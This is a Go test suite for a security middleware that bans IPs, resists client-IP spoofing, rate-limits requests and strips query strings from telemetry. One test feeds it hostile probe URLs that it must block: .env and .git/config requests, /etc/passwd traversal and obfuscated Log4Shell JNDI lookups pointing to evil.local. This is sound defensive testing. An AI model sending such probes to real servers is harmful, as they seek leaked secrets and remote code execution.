package guard_bouncer

import (
	"compress/gzip"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestIPExtractorAntiSpoofing(t *testing.T) {
	ext, err := NewIPExtractor("CF-Connecting-IP", []string{"173.245.48.0/20", "127.0.0.1/32"})
	if err != nil {
		t.Fatalf("NewIPExtractor: %v", err)
	}

	// Untrusted proxy tries to spoof header -> must ignore header and return RemoteAddr.
	reqUntrusted := httptest.NewRequest(http.MethodGet, "http://app.local/", nil)
	reqUntrusted.RemoteAddr = "203.0.113.55:44123"
	reqUntrusted.Header.Set("CF-Connecting-IP", "1.2.3.4")
	ip, ok := ext.Extract(reqUntrusted)
	if !ok || ip.String() != "203.0.113.55" {
		t.Fatalf("expected 203.0.113.55, got %v (ok=%v)", ip, ok)
	}

	// Trusted proxy forwards real client IP -> must trust header.
	reqTrusted := httptest.NewRequest(http.MethodGet, "http://app.local/", nil)
	reqTrusted.RemoteAddr = "173.245.48.10:55555"
	reqTrusted.Header.Set("CF-Connecting-IP", "198.51.100.77")
	ip, ok = ext.Extract(reqTrusted)
	if !ok || ip.String() != "198.51.100.77" {
		t.Fatalf("expected 198.51.100.77, got %v (ok=%v)", ip, ok)
	}
}

func TestDecisionCacheMatchingAndExpiry(t *testing.T) {
	cache := NewDecisionCache()
	now := time.Now().Unix()

	cache.ApplyChanges([]DecisionChange{
		{Rev: 1, Action: "ban", TargetType: "ip", Target: "203.0.113.10", StatusCode: 403, ExpiresAt: now + 300},
		{Rev: 2, Action: "ban", TargetType: "cidr", Target: "198.51.100.0/24", StatusCode: 429, ExpiresAt: now + 300},
		{Rev: 3, Action: "ban", TargetType: "domain", Target: "*.evil.example", StatusCode: 403, ExpiresAt: 0},
		{Rev: 4, Action: "ban", TargetType: "ip", Target: "203.0.113.99", StatusCode: 403, ExpiresAt: now - 10},
	}, true, now)

	// IP match
	if rule, ok := cache.Match(netip.MustParseAddr("203.0.113.10"), "ok.local", now); !ok || rule.StatusCode != 403 {
		t.Fatalf("expected IP block 403, got ok=%v rule=%+v", ok, rule)
	}
	// CIDR match
	if rule, ok := cache.Match(netip.MustParseAddr("198.51.100.42"), "ok.local", now); !ok || rule.StatusCode != 429 {
		t.Fatalf("expected CIDR block 429, got ok=%v rule=%+v", ok, rule)
	}
	// Wildcard domain match
	if rule, ok := cache.Match(netip.MustParseAddr("192.0.2.1"), "sub.evil.example", now); !ok || rule.StatusCode != 403 {
		t.Fatalf("expected domain block 403, got ok=%v rule=%+v", ok, rule)
	}
	// Already expired rule must NOT match
	if _, ok := cache.Match(netip.MustParseAddr("203.0.113.99"), "ok.local", now); ok {
		t.Fatalf("expected expired IP not to match")
	}
	// Local expiration after time passes
	if _, ok := cache.Match(netip.MustParseAddr("203.0.113.10"), "ok.local", now+301); ok {
		t.Fatalf("expected IP to expire locally")
	}

	// Unban delta
	cache.ApplyChanges([]DecisionChange{
		{Rev: 5, Action: "unban", TargetType: "ip", Target: "203.0.113.10"},
	}, false, now)
	if _, ok := cache.Match(netip.MustParseAddr("203.0.113.10"), "ok.local", now); ok {
		t.Fatalf("expected IP to be unbanned")
	}
}

func TestWindowAggregatorLGPDAndRollup(t *testing.T) {
	agg := NewWindowAggregator(100)
	for i := 0; i < 50; i++ {
		agg.Add(RawEvent{
			IP:      "203.0.113.8",
			Host:    "app.example.com",
			Method:  "POST",
			Path:    "/api/login?token=secret123&email=user@test.com",
			UA:      "sqlmap/1.8",
			Status:  401,
			DurMs:   10,
			Blocked: false,
		})
	}

	events, dropped := agg.Flush()
	if dropped != 0 {
		t.Fatalf("expected 0 dropped, got %d", dropped)
	}
	if len(events) != 1 {
		t.Fatalf("expected 1 aggregated event, got %d", len(events))
	}
	if events[0].Count != 50 {
		t.Fatalf("expected count=50, got %d", events[0].Count)
	}
	if events[0].Path != "/api/login" {
		t.Fatalf("query string must be stripped for LGPD, got %q", events[0].Path)
	}
}

func TestBouncerEndToEndSyncAndTelemetry(t *testing.T) {
	var (
		mu       sync.Mutex
		received []EventBatch
	)

	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/v1/decisions":
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(DecisionsResponse{
				NextCursor: 1,
				Reset:      true,
				HasMore:    false,
				ServerTime: time.Now().Unix(),
				Changes: []DecisionChange{
					{Rev: 1, Action: "ban", TargetType: "ip", Target: "203.0.113.66", StatusCode: 403, ExpiresAt: time.Now().Unix() + 600},
				},
			})
		case "/v1/events":
			gz, err := gzip.NewReader(r.Body)
			if err != nil {
				http.Error(w, "bad gzip", http.StatusBadRequest)
				return
			}
			defer gz.Close()
			var batch EventBatch
			if err := json.NewDecoder(gz).Decode(&batch); err != nil {
				http.Error(w, "bad json", http.StatusBadRequest)
				return
			}
			mu.Lock()
			received = append(received, batch)
			mu.Unlock()
			w.WriteHeader(http.StatusAccepted)
		default:
			http.NotFound(w, r)
		}
	}))
	defer backend.Close()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	upstream := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("ok"))
	})

	cfg := CreateConfig()
	cfg.BackendURL = backend.URL
	cfg.APIKey = "test-key"
	cfg.AgentID = "test-agent"
	cfg.SyncInterval = "50ms"
	cfg.FlushInterval = "80ms"

	handler, err := New(ctx, upstream, cfg, "guard-test")
	if err != nil {
		t.Fatalf("New: %v", err)
	}

	// Wait briefly for initial sync
	time.Sleep(120 * time.Millisecond)

	// Blocked IP receives 403 without hitting upstream
	reqBlocked := httptest.NewRequest(http.MethodGet, "http://app.local/secret", nil)
	reqBlocked.RemoteAddr = "203.0.113.66:12345"
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, reqBlocked)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for banned IP, got %d", rec.Code)
	}

	// Allowed IP receives 200
	reqAllowed := httptest.NewRequest(http.MethodGet, "http://app.local/hello", nil)
	reqAllowed.RemoteAddr = "192.0.2.5:12345"
	rec2 := httptest.NewRecorder()
	handler.ServeHTTP(rec2, reqAllowed)
	if rec2.Code != http.StatusOK {
		t.Fatalf("expected 200 for allowed IP, got %d", rec2.Code)
	}

	// Wait for telemetry flush
	time.Sleep(160 * time.Millisecond)

	mu.Lock()
	defer mu.Unlock()
	if len(received) == 0 {
		t.Fatalf("expected at least 1 telemetry batch received")
	}
}

func TestBouncerFailOpenWhenBackendDown(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	upstream := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	})

	cfg := CreateConfig()
	cfg.BackendURL = "http://127.0.0.1:1" // Unreachable port
	cfg.SyncInterval = "100ms"
	cfg.FlushInterval = "100ms"

	handler, err := New(ctx, upstream, cfg, "fail-open-test")
	if err != nil {
		t.Fatalf("New: %v", err)
	}

	req := httptest.NewRequest(http.MethodGet, "http://app.local/", nil)
	req.RemoteAddr = "192.0.2.10:9999"
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("fail-open violated: expected 200, got %d", rec.Code)
	}
}

func BenchmarkBouncerServeHTTP(b *testing.B) {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	upstream := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	})

	cfg := CreateConfig()
	cfg.BackendURL = "http://127.0.0.1:1"
	cfg.SyncInterval = "10m"
	cfg.FlushInterval = "10m"

	handler, err := New(ctx, upstream, cfg, "bench")
	if err != nil {
		b.Fatalf("New: %v", err)
	}

	req := httptest.NewRequest(http.MethodGet, "http://app.local/api/items", nil)
	req.RemoteAddr = "192.0.2.55:12345"

	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
	}
}

func TestRadixTrieIPv4IPv6AndAllowlistSync(t *testing.T) {
	cache := NewDecisionCache()
	now := time.Now().Unix()

	changes := []DecisionChange{
		{Rev: 1, Action: "ban", TargetType: "cidr", Target: "198.51.100.0/24", StatusCode: 403, ExpiresAt: now + 300},
		{Rev: 2, Action: "ban", TargetType: "cidr", Target: "198.51.100.128/25", StatusCode: 429, ExpiresAt: now + 300},
		{Rev: 3, Action: "ban", TargetType: "cidr", Target: "2001:db8:abcd::/48", StatusCode: 403, ExpiresAt: now + 300},
	}
	allowlist := []AllowlistEntry{
		{TargetType: "ip", Target: "198.51.100.130"},
		{TargetType: "cidr", Target: "10.0.0.0/8"},
		{TargetType: "cidr", Target: "2001:db8:abcd:1::/64"},
		{TargetType: "domain", Target: "*.trusted.local"},
	}

	cache.ApplySync(changes, allowlist, true, now)

	// Most specific CIDR wins (429 on /25 vs 403 on /24)
	if rule, ok := cache.Match(netip.MustParseAddr("198.51.100.200"), "app.local", now); !ok || rule.StatusCode != 429 {
		t.Fatalf("expected 429 from /25, got ok=%v rule=%+v", ok, rule)
	}
	// Broader /24 matches outside /25
	if rule, ok := cache.Match(netip.MustParseAddr("198.51.100.10"), "app.local", now); !ok || rule.StatusCode != 403 {
		t.Fatalf("expected 403 from /24, got ok=%v rule=%+v", ok, rule)
	}
	// IPv6 CIDR ban
	if rule, ok := cache.Match(netip.MustParseAddr("2001:db8:abcd:2::1"), "app.local", now); !ok || rule.StatusCode != 403 {
		t.Fatalf("expected 403 from IPv6 /48, got ok=%v rule=%+v", ok, rule)
	}
	// Allowlist IP overrides CIDR ban
	if !cache.IsAllowlisted(netip.MustParseAddr("198.51.100.130"), "app.local") {
		t.Fatalf("expected 198.51.100.130 to be allowlisted")
	}
	if _, ok := cache.Match(netip.MustParseAddr("198.51.100.130"), "app.local", now); ok {
		t.Fatalf("allowlisted IP must not be blocked")
	}
	// Allowlist IPv6 CIDR overrides IPv6 /48 ban
	if !cache.IsAllowlisted(netip.MustParseAddr("2001:db8:abcd:1::42"), "app.local") {
		t.Fatalf("expected IPv6 /64 to be allowlisted")
	}
	if _, ok := cache.Match(netip.MustParseAddr("2001:db8:abcd:1::42"), "app.local", now); ok {
		t.Fatalf("allowlisted IPv6 CIDR must not be blocked")
	}
	// Allowlist IPv4 CIDR and wildcard domain
	if !cache.IsAllowlisted(netip.MustParseAddr("10.20.30.40"), "app.local") {
		t.Fatalf("expected 10.0.0.0/8 to be allowlisted")
	}
	if !cache.IsAllowlisted(netip.MustParseAddr("192.0.2.1"), "api.trusted.local") {
		t.Fatalf("expected wildcard domain to be allowlisted")
	}
}

func BenchmarkRadixTrieLookup20kCIDRs(b *testing.B) {
	cache := NewDecisionCache()
	now := time.Now().Unix()
	changes := make([]DecisionChange, 0, 20000)
	for i := 0; i < 20000; i++ {
		o1 := 11 + (i / 65536)
		o2 := (i / 256) % 256
		o3 := i % 256
		changes = append(changes, DecisionChange{
			Rev:        int64(i + 1),
			Action:     "ban",
			TargetType: "cidr",
			Target:     fmt.Sprintf("%d.%d.%d.0/24", o1, o2, o3),
			StatusCode: 403,
			ExpiresAt:  now + 3600,
		})
	}
	cache.ApplySync(changes, nil, true, now)

	ipHit := netip.MustParseAddr("11.78.31.42")
	ipMiss := netip.MustParseAddr("203.0.113.10")

	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		if i%2 == 0 {
			cache.Match(ipHit, "app.local", now)
		} else {
			cache.Match(ipMiss, "app.local", now)
		}
	}
}

func TestHighConfidenceURLProbesAndZeroLogLGPD(t *testing.T) {
	var (
		mu       sync.Mutex
		received []EventBatch
	)

	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/v1/decisions":
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(DecisionsResponse{
				NextCursor: 1,
				Reset:      true,
				ServerTime: time.Now().Unix(),
				Allowlist: []AllowlistEntry{
					{TargetType: "ip", Target: "198.51.100.99"},
				},
			})
		case "/v1/events":
			gz, err := gzip.NewReader(r.Body)
			if err != nil {
				http.Error(w, "bad gzip", http.StatusBadRequest)
				return
			}
			defer gz.Close()
			var batch EventBatch
			if err := json.NewDecoder(gz).Decode(&batch); err != nil {
				http.Error(w, "bad json", http.StatusBadRequest)
				return
			}
			mu.Lock()
			received = append(received, batch)
			mu.Unlock()
			w.WriteHeader(http.StatusAccepted)
		default:
			http.NotFound(w, r)
		}
	}))
	defer backend.Close()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	upstream := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	})

	cfg := CreateConfig()
	cfg.BackendURL = backend.URL
	cfg.APIKey = "test-key"
	cfg.AgentID = "probe-agent"
	cfg.SyncInterval = "50ms"
	cfg.FlushInterval = "80ms"

	handler, err := New(ctx, upstream, cfg, "probe-test")
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	time.Sleep(120 * time.Millisecond)

	probeURLs := []string{
		"http://app.local/.env",
		"http://app.local/.git/config",
		"http://app.local/wp-config.php",
		"http://app.local/phpinfo",
		"http://app.local/assets/../../etc/passwd",
		"http://app.local/assets/..%2f..%2fetc/passwd",
		"http://app.local/search?q=${jndi:ldap://evil.local/a}&secret=123",
		"http://app.local/search?q=%24%7Bjndi%3Aldap://evil.local/a%7D&secret=456",
		"http://app.local/search?q=${${lower:j}ndi:ldap://evil.local/a}",
	}

	for _, u := range probeURLs {
		req := httptest.NewRequest(http.MethodGet, u, nil)
		req.RemoteAddr = "203.0.113.77:5555"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusForbidden {
			t.Fatalf("expected 403 for probe %s, got %d", u, rec.Code)
		}
	}

	// Legitimate search queries mentioning ../ or /.env must NOT false-positive
	safeQueryURLs := []string{
		"http://app.local/docs/search?q=../relative-imports",
		"http://app.local/docs/search?q=how+to+use+/.env+files",
	}
	for _, u := range safeQueryURLs {
		req := httptest.NewRequest(http.MethodGet, u, nil)
		req.RemoteAddr = "203.0.113.79:5555"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("expected 200 for safe query %s, got %d", u, rec.Code)
		}
	}

	// Allowlisted IP must bypass local probe blocking
	reqAllow := httptest.NewRequest(http.MethodGet, "http://app.local/.env", nil)
	reqAllow.RemoteAddr = "198.51.100.99:5555"
	recAllow := httptest.NewRecorder()
	handler.ServeHTTP(recAllow, reqAllow)
	if recAllow.Code != http.StatusOK {
		t.Fatalf("expected allowlisted IP to pass probe check with 200, got %d", recAllow.Code)
	}

	// Normal request must pass
	reqOK := httptest.NewRequest(http.MethodGet, "http://app.local/api/health", nil)
	reqOK.RemoteAddr = "203.0.113.78:5555"
	recOK := httptest.NewRecorder()
	handler.ServeHTTP(recOK, reqOK)
	if recOK.Code != http.StatusOK {
		t.Fatalf("expected 200 for normal path, got %d", recOK.Code)
	}

	time.Sleep(160 * time.Millisecond)

	mu.Lock()
	defer mu.Unlock()
	foundHint := false
	for _, b := range received {
		for _, ev := range b.Events {
			if ev.RuleHint == "bad_url_probe" {
				foundHint = true
			}
			if strings.Contains(ev.Path, "?") || strings.Contains(ev.Path, "secret") || strings.Contains(ev.Path, "jndi") || (len(ev.Path) > 0 && ev.Path[0] != '/') {
				t.Fatalf("LGPD violation: unsanitized path %q", ev.Path)
			}
		}
	}
	if !foundHint {
		t.Fatalf("expected telemetry event with rule_hint=bad_url_probe")
	}
}

func TestLocalCircuitBreakerBurstAllowlistAndCardinalityCap(t *testing.T) {
	// 1. Unit test cardinality cap + window reset
	cb := newLocalCircuitBreaker(3, 5, 2)
	now := int64(1000)
	ip1 := netip.MustParseAddr("203.0.113.1")
	ip2 := netip.MustParseAddr("203.0.113.2")
	ip3 := netip.MustParseAddr("203.0.113.3")

	for i := 0; i < 3; i++ {
		if cb.Trip(ip1, now) {
			t.Fatalf("ip1 req %d should not trip", i+1)
		}
	}
	if !cb.Trip(ip1, now) {
		t.Fatalf("ip1 req 4 should trip circuit breaker")
	}
	if cb.Trip(ip2, now) {
		t.Fatalf("ip2 req 1 should not trip")
	}
	// Cardinality cap = 2 reached: ip3 must fail-open
	if cb.Trip(ip3, now) {
		t.Fatalf("ip3 beyond maxKeys must fail-open")
	}
	if cb.Len() != 2 {
		t.Fatalf("expected map size capped at 2, got %d", cb.Len())
	}
	// Window reset after 5s
	if cb.Trip(ip1, now+5) {
		t.Fatalf("ip1 should reset after window")
	}

	// 2. End-to-end Bouncer test: 429 on burst + allowlist bypass
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/v1/decisions":
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(DecisionsResponse{
				NextCursor: 1,
				Reset:      true,
				ServerTime: time.Now().Unix(),
				Allowlist: []AllowlistEntry{
					{TargetType: "ip", Target: "198.51.100.50"},
				},
			})
		case "/v1/events":
			w.WriteHeader(http.StatusAccepted)
		}
	}))
	defer backend.Close()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	upstream := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	})

	cfg := CreateConfig()
	cfg.BackendURL = backend.URL
	cfg.APIKey = "test-key"
	cfg.SyncInterval = "50ms"
	cfg.FlushInterval = "1s"
	cfg.LocalBurstLimit = 5
	cfg.LocalBurstWindow = "7s"

	handler, err := New(ctx, upstream, cfg, "cb-test")
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	time.Sleep(120 * time.Millisecond)

	// Attacker sends 6 requests -> 6th returns 429 immediately with dynamic Retry-After
	for i := 1; i <= 6; i++ {
		req := httptest.NewRequest(http.MethodGet, "http://app.local/api", nil)
		req.RemoteAddr = "203.0.113.88:1234"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if i <= 5 && rec.Code != http.StatusOK {
			t.Fatalf("req %d expected 200, got %d", i, rec.Code)
		}
		if i == 6 {
			if rec.Code != http.StatusTooManyRequests {
				t.Fatalf("req 6 expected 429, got %d", rec.Code)
			}
			if got := rec.Header().Get("Retry-After"); got != "7" {
				t.Fatalf("expected Retry-After=7 matching LocalBurstWindow, got %q", got)
			}
		}
	}

	// Allowlisted IP sends 10 requests -> never tripped
	for i := 1; i <= 10; i++ {
		req := httptest.NewRequest(http.MethodGet, "http://app.local/api", nil)
		req.RemoteAddr = "198.51.100.50:1234"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("allowlisted req %d expected 200, got %d", i, rec.Code)
		}
	}
}

func TestColdStartSystemAllowlistAndLazyTrieReuse(t *testing.T) {
	// Before any backend sync, loopback and RFC1918 MUST be allowlisted (Invariant #5)
	cache := NewDecisionCache()
	for _, raw := range []string{"127.0.0.1", "::1", "10.0.0.5", "172.16.10.2", "192.168.1.99"} {
		ip := netip.MustParseAddr(raw)
		if !cache.IsAllowlisted(ip, "app.local") {
			t.Fatalf("expected %s to be allowlisted on cold start", raw)
		}
	}

	now := time.Now().Unix()
	cache.ApplySync([]DecisionChange{
		{Rev: 1, Action: "ban", TargetType: "cidr", Target: "198.51.100.0/24", StatusCode: 403, ExpiresAt: now + 300},
	}, nil, true, now)

	snap1 := cache.snap.Load().(*DecisionSnapshot)

	// IP-only delta with nil allowlist must reuse both immutable tries without rebuilding them
	cache.ApplySync([]DecisionChange{
		{Rev: 2, Action: "ban", TargetType: "ip", Target: "203.0.113.99", StatusCode: 403, ExpiresAt: now + 300},
	}, nil, false, now)

	snap2 := cache.snap.Load().(*DecisionSnapshot)
	if snap1.cidrTrie != snap2.cidrTrie {
		t.Fatalf("expected cidrTrie pointer to be reused when no CIDR changed")
	}
	if snap1.allowTrie != snap2.allowTrie {
		t.Fatalf("expected allowTrie pointer to be reused when allowlist was omitted")
	}
}

func TestConcurrentServeHTTPAndSyncRace(t *testing.T) {
	cache := NewDecisionCache()
	cb := newLocalCircuitBreaker(50, 5, defaultMaxBurstKeys)
	now := time.Now().Unix()

	var wg sync.WaitGroup
	// Concurrent readers simulating ServeHTTP hot path
	for g := 0; g < 16; g++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			ip := netip.MustParseAddr(fmt.Sprintf("203.0.113.%d", (id%200)+1))
			for i := 0; i < 200; i++ {
				_, _, _ = cache.MatchOrAllowlisted(ip, "app.local", now)
				_ = cb.Trip(ip, now)
			}
		}(g)
	}
	// Concurrent writer simulating syncWorker updates
	wg.Add(1)
	go func() {
		defer wg.Done()
		for i := 0; i < 50; i++ {
			cache.ApplySync([]DecisionChange{
				{Rev: int64(i + 1), Action: "ban", TargetType: "ip", Target: fmt.Sprintf("198.51.100.%d", (i%200)+1), StatusCode: 403, ExpiresAt: now + 300},
			}, nil, false, now)
		}
	}()
	wg.Wait()
}

func TestScopedRoutePoliciesAndStaticExclusions(t *testing.T) {
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/v1/decisions":
			_ = json.NewEncoder(w).Encode(DecisionsResponse{
				NextCursor:   1,
				Reset:        true,
				ServerTime:   time.Now().Unix(),
				PoliciesHash: "polhash1",
				Policies: []RoutePolicy{
					{
						ID:                  "global-assets-exclude",
						ExcludePathPrefixes: []string{"/assets/", "/_next/static/"},
					},
					{
						ID:             "login-strict",
						Hosts:          []string{"api.example.com"},
						Methods:        []string{"POST"},
						PathPrefixes:   []string{"/api/login"},
						BurstLimit:     2,
						BurstWindowSec: 10,
					},
				},
			})
		case "/v1/events":
			w.WriteHeader(http.StatusAccepted)
		}
	}))
	defer backend.Close()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	upstream := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	})

	cfg := CreateConfig()
	cfg.BackendURL = backend.URL
	cfg.APIKey = "test-key"
	cfg.SyncInterval = "50ms"
	cfg.FlushInterval = "1s"
	cfg.LocalBurstLimit = 3
	cfg.LocalBurstWindow = "5s"

	handler, err := New(ctx, upstream, cfg, "scoped-cb-test")
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	time.Sleep(120 * time.Millisecond)

	// 1. Static assets excluded from burst counting even after 10 requests
	for i := 0; i < 10; i++ {
		req := httptest.NewRequest(http.MethodGet, "http://api.example.com/assets/app.js", nil)
		req.Host = "api.example.com"
		req.RemoteAddr = "203.0.113.10:1234"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("static asset req %d expected 200, got %d", i, rec.Code)
		}
	}

	// 2. Scoped rule POST api.example.com /api/login trips at > 2 (3rd req = 429 with Retry-After=10)
	for i := 1; i <= 3; i++ {
		req := httptest.NewRequest(http.MethodPost, "http://api.example.com/api/login", nil)
		req.Host = "api.example.com"
		req.RemoteAddr = "203.0.113.10:1234"
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if i <= 2 && rec.Code != http.StatusOK {
			t.Fatalf("login req %d expected 200, got %d", i, rec.Code)
		}
		if i == 3 {
			if rec.Code != http.StatusTooManyRequests {
				t.Fatalf("login req 3 expected 429, got %d", rec.Code)
			}
			if got := rec.Header().Get("Retry-After"); got != "10" {
				t.Fatalf("expected Retry-After=10 for scoped rule, got %q", got)
			}
		}
	}

	// 3. Same IP on different host or different method is isolated from login-strict counter
	reqOther := httptest.NewRequest(http.MethodGet, "http://other.example.com/api/login", nil)
	reqOther.Host = "other.example.com"
	reqOther.RemoteAddr = "203.0.113.10:1234"
	recOther := httptest.NewRecorder()
	handler.ServeHTTP(recOther, reqOther)
	if recOther.Code != http.StatusOK {
		t.Fatalf("other host expected 200, got %d", recOther.Code)
	}
}

func BenchmarkEvaluateBurstPolicy(b *testing.B) {
	cache := NewDecisionCache()
	now := time.Now().Unix()
	cache.ApplySyncFull(nil, nil, []RoutePolicy{
		{ID: "ex", ExcludePathPrefixes: []string{"/assets/", "/static/"}},
		{ID: "api-ai", Hosts: []string{"*.example.com"}, Methods: []string{"POST"}, PathPrefixes: []string{"/api/ai/"}, BurstLimit: 10, BurstWindowSec: 5},
	}, true, now)

	ip := netip.MustParseAddr("203.0.113.77")
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		_, _, _, _, _ = cache.EvaluateBurstPolicy(ip, "api.example.com", "POST", "/api/ai/chat", now)
	}
}

func TestScopedPolicyExcludeFallsBackToGlobalAndZeroGlobalLimitStillEnforcesScoped(t *testing.T) {
	cache := NewDecisionCache()
	now := time.Now().Unix()
	cache.ApplySyncFull(nil, nil, []RoutePolicy{
		{
			ID:                  "strict-api",
			Hosts:               []string{"api.example.com"},
			PathPrefixes:        []string{"/api/"},
			ExcludePathPrefixes: []string{"/api/webhook"},
			BurstLimit:          5,
			BurstWindowSec:      10,
		},
	}, true, now)

	ip := netip.MustParseAddr("203.0.113.44")
	// /api/webhook is excluded from strict-api, so it must NOT match strict-api AND must NOT globally skip burst
	_, _, _, skipBurst, pol := cache.EvaluateBurstPolicy(ip, "api.example.com", "POST", "/api/webhook", now)
	if skipBurst {
		t.Fatal("scoped rule exclude_path_prefixes must not globally disable burst limiting")
	}
	if pol != nil {
		t.Fatalf("expected nil policy for excluded path, got %+v", pol)
	}

	// Global limit=0 disables global Trip() but still enforces TripScoped()
	cb := newLocalCircuitBreaker(0, 5, defaultMaxBurstKeys)
	if cb == nil {
		t.Fatal("expected limiter instance when limit == 0 so scoped policies remain active")
	}
	if cb.Trip(ip, now) {
		t.Fatal("global Trip() must not trip when global limit == 0")
	}
	if cb.TripScoped(ip, 42, 1, 5, now) {
		t.Fatal("first scoped request should not trip")
	}
	if !cb.TripScoped(ip, 42, 1, 5, now) {
		t.Fatal("second scoped request should trip even with global limit == 0")
	}
}
